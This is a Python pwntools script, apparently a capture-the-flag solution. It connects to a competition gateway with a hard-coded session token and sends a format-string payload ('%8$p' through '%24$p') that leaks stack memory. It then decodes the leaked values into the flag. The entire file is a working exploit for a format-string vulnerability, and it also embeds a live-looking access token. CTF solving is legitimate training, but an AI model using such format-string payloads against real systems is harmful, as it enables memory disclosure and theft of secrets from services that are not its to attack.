from pwn import remote


HOST = "gateway.sanchoi.iahn.hanoi.vn"
PORT = 30037
TOKEN = "eyJleHAiOjE3NzU4NzM1MjIsInJvdXRlIjoidGVhbS0xMC0zLXB3bmZvcm1hdHN0cmluZy0xNzc1ODcxNzE1In0.H2HOwJ2CqX9Sjra7WNqhQifNBTLwhFL9iwlV6UdXWJM"


def get_session():
    io = remote(HOST, PORT)
    io.sendline(TOKEN.encode())
    return io


def hex_to_ascii(hex_val: str) -> str:
    if hex_val in {"(nil)", "0x0"}:
        return ""
    try:
        raw = hex_val.replace("0x", "")
        if len(raw) % 2:
            raw = "0" + raw
        data = bytes.fromhex(raw)[::-1]
        return "".join(chr(b) for b in data if 32 <= b <= 126)
    except Exception:
        return ""


def exploit():
    io = get_session()
    io.recvuntil(b"Diagnostic Query):")

    # Leak a slice of stack values that contains the flag bytes.
    payload = " ".join(f"%{i}$p" for i in range(8, 25))
    io.sendline(payload.encode())

    io.recvuntil(b"Vibe_Core:\n")
    leaked = io.recvline().decode().strip()
    io.close()

    print("Raw leak:", leaked)
    decoded = "".join(hex_to_ascii(part) for part in leaked.split())
    print("Decoded:", decoded)


if __name__ == "__main__":
    exploit()
